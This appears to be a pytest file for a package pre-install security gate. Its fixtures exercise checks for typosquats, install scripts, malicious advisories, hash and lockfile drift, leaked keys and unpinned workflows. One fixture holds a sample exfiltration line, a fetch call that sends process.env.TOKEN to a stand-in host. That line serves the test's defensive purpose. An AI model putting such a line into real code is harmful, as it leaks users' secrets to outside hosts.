"""Every pre-install check has a pass fixture and a fail fixture. No network."""

import json
import subprocess
from datetime import datetime, timezone
from pathlib import Path

from shipgate.preinstall import evaluate

ROOT = Path(__file__).resolve().parents[2]
NOW = datetime(2026, 12, 1, tzinfo=timezone.utc)
PIN = "actions/checkout@" + "ab" * 20


def safe_npm() -> dict:
    meta = {"name": "example-widget", "version": "1.3.0"}
    integrity = {"example-widget@1.3.0": "sha512-good"}
    return {
        "ecosystem": "npm",
        "phase": "install",
        "package_name": "example-widget",
        "version": "1.3.0",
        "published_at": "2020-01-01T00:00:00Z",
        "scripts": {},
        "native_build": False,
        "publisher": "example-team",
        "previous_publisher": "example-team",
        "added_dependencies": [],
        "advisory_ids": [],
        "resolved": "https://registry.npmjs.org/example-widget/-/example-widget-1.3.0.tgz",
        "file_sha256": "b" * 64,
        "source_excerpt": "module.exports = function (value) { return value }",
        "diff_text": "",
        "manifest_integrity": integrity,
        "lock_integrity": dict(integrity),
        "workflows": [{"uses": PIN, "on": ["push"], "permissions": "contents: read"}],
        "provenance": "verified",
        "dockerfile": "FROM python:3.12.1\nUSER nobody\n",
        "licence": "MIT",
        "deprecated": False,
        "yanked": False,
        "published_metadata": meta,
        "tarball_metadata": dict(meta),
    }


def ids(report: dict) -> dict[str, str]:
    return {item["id"]: item["decision"] for item in report["checks"]}


def test_safe_npm_and_pypi_allow():
    npm = evaluate(safe_npm(), NOW)
    assert npm["decision"] == "allow"
    assert npm["install"] is True
    pypi = safe_npm()
    pypi["ecosystem"] = "pypi"
    pypi["resolved"] = "https://files.pythonhosted.org/packages/aa/example_widget-1.3.0-py3-none-any.whl"
    assert evaluate(pypi, NOW)["decision"] == "allow"


def test_each_install_check_fails_on_its_fixture():
    young = safe_npm()
    young["published_at"] = "2026-11-30T00:00:00Z"
    assert ids(evaluate(young, NOW))["1"] == "hold"

    scripts = safe_npm()
    scripts["scripts"] = {"postinstall": "node -e process.exit(0)"}
    assert ids(evaluate(scripts, NOW))["2"] == "hold"

    squat = safe_npm()
    squat["package_name"] = "lodahs"
    assert ids(evaluate(squat, NOW))["3"] == "hold"

    owner = safe_npm()
    owner["publisher"] = "new-user"
    assert ids(evaluate(owner, NOW))["4"] == "hold"

    malicious = safe_npm()
    malicious["advisory_ids"] = ["MAL-2026-0001"]
    assert ids(evaluate(malicious, NOW))["5"] == "block"

    git = safe_npm()
    git["resolved"] = "git+https://example.invalid/example-widget.git"
    assert ids(evaluate(git, NOW))["6"] == "block"

    hashed = safe_npm()
    hashed["file_sha256"] = "a" * 64
    assert ids(evaluate(hashed, NOW))["7"] == "block"

    exfil = safe_npm()
    exfil["source_excerpt"] = "fetch('https://example.invalid', {body: process.env.TOKEN})"
    assert ids(evaluate(exfil, NOW))["8"] == "hold"

    missing = safe_npm()
    del missing["published_at"]
    undecided = evaluate(missing, NOW)
    assert undecided["decision"] == "block"
    assert undecided["install"] is False
    assert ids(undecided)["9"] == "block"


def test_extra_checks_fail_and_pass():
    secret = safe_npm()
    secret["diff_text"] = "AKIAEXAMPLEKEY000001"
    assert ids(evaluate(secret, NOW))["e1"] == "block"
    drift = safe_npm()
    drift["lock_integrity"] = {"example-widget@1.3.0": "sha512-other"}
    assert ids(evaluate(drift, NOW))["e2"] == "block"
    unpinned = safe_npm()
    unpinned["workflows"] = [{"uses": "actions/checkout@v4", "on": ["push"], "permissions": "contents: read"}]
    assert ids(evaluate(unpinned, NOW))["e3"] == "hold"
    target = safe_npm()
    target["workflows"] = [{"uses": PIN, "on": ["pull_request_target"], "permissions": "contents: read"}]
    assert ids(evaluate(target, NOW))["e3"] == "block"
    provenance = safe_npm()
    provenance["provenance"] = "failed"
    assert ids(evaluate(provenance, NOW))["e4"] == "block"
    image = safe_npm()
    image["dockerfile"] = "FROM python:latest\nUSER nobody\n"
    assert ids(evaluate(image, NOW))["e5"] == "hold"
    licence = safe_npm()
    licence["licence"] = "GPL-3.0"
    assert ids(evaluate(licence, NOW))["e6"] == "hold"
    old = safe_npm()
    old["deprecated"] = True
    assert ids(evaluate(old, NOW))["e7"] == "hold"
    yanked = safe_npm()
    yanked["yanked"] = True
    assert ids(evaluate(yanked, NOW))["e8"] == "block"
    confused = safe_npm()
    confused["tarball_metadata"] = {"name": "example-widget", "version": "9.9.9"}
    assert ids(evaluate(confused, NOW))["e9"] == "block"


def test_merge_and_release_checks():
    merge = safe_npm()
    merge["phase"] = "merge"
    merge["added_packages"] = [safe_npm()]
    merge["vuln_ids"] = []
    assert evaluate(merge, NOW)["decision"] == "allow"
    risky = safe_npm()
    risky["phase"] = "merge"
    added = safe_npm()
    added["advisory_ids"] = ["MAL-2026-0001"]
    risky["added_packages"] = [added]
    risky["vuln_ids"] = ["CVE-2026-114938"]
    report = evaluate(risky, NOW)
    assert ids(report)["10"] == "block"
    assert ids(report)["11"] == "hold"

    release = safe_npm()
    release["phase"] = "release"
    release["blast"] = {"impact": "limited"}
    release["transaction_shown"] = {"to": "ledger.internal", "amount": 1}
    release["transaction_signed"] = {"to": "ledger.internal", "amount": 1}
    release["spoken_go"] = {"artefact_sha256": "ab" * 32, "bound_sha256": "ab" * 32}
    release["rollout"] = {"spike": False}
    assert ids(evaluate(release, NOW))["15"] == "allow"
    mismatch = dict(release)
    mismatch["transaction_signed"] = {"to": "elsewhere", "amount": 1}
    assert ids(evaluate(mismatch, NOW))["13"] == "block"
    spike = dict(release)
    spike["rollout"] = {"spike": True, "silence": False}
    assert ids(evaluate(spike, NOW))["16"] == "hold"


def test_preinstall_endpoint_blocks_and_audits(client):
    body = safe_npm()
    body["advisory_ids"] = ["MAL-2026-0001"]
    opened = client.post("/api/v1/preinstall", json=body).json()
    assert opened["install"] is False
    assert opened["decision"] == "block"
    viewed = client.get(f"/api/v1/gates/{opened['gate_id']}").json()
    assert any(event["kind"] == "preinstall.checked" for event in viewed["audit_events"])
    assert any(event["kind"] == "preinstall.ticket" and event["payload"]["sent"] is False for event in viewed["audit_events"])
    assert "MAL-2026-0001" in viewed["session"]["prompt"]


def test_cli_and_ci_hook_fail_closed(tmp_path):
    path = tmp_path / "pkg.json"
    body = safe_npm()
    del body["published_at"]
    path.write_text(json.dumps(body), encoding="utf-8")
    cli = subprocess.run(
        [str(ROOT / "backend" / ".venv" / "bin" / "python"), str(ROOT / "scripts" / "preinstall_gate.py"), str(path)],
        capture_output=True,
        text=True,
        check=False,
    )
    assert cli.returncode == 1
    assert "fail closed" in cli.stdout
    hook = subprocess.run(
        [str(ROOT / "backend" / ".venv" / "bin" / "python"), str(ROOT / "scripts" / "ci_preinstall.py"), str(path)],
        capture_output=True,
        text=True,
        check=False,
    )
    assert hook.returncode == 1
    assert "fail closed" in hook.stdout
